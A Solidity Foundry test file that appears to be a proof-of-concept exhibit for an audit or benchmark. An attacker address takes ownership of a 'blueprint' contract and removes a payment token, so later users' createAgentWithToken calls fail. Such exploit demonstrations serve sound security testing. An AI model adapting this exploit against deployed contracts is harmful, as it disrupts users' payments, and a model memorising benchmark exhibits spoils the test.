// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_432_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Setup: register payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund and approve user1
        address user1 = address(0x1111);
        mockToken.mint(user1, 1000e18);
        vm.prank(user1);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Probe before: user1 creates agent with token
        bytes32 pid1 = keccak256("project1");
        vm.prank(user1);
        bool okBefore = _probe(
            "createAgentWithToken",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid1, "proposal", address(0), "url", address(mockToken)
            )
        );
        assertTrue(okBefore, "before probe failed");

        // Attacker: transfer ownership then remove payment address
        blueprint.transferOwnership(attacker);
        vm.prank(attacker);
        blueprint.removePaymentAddress(address(mockToken));

        // Fund and approve user2
        address user2 = address(0x2222);
        mockToken.mint(user2, 1000e18);
        vm.prank(user2);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Probe after: fresh user2 creates agent with token
        bytes32 pid2 = keccak256("project2");
        vm.prank(user2);
        bool okAfter = _probe(
            "createAgentWithToken",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid2, "proposal", address(0), "url", address(mockToken)
            )
        );
        assertFalse(okAfter, "after probe should fail");
    }
}
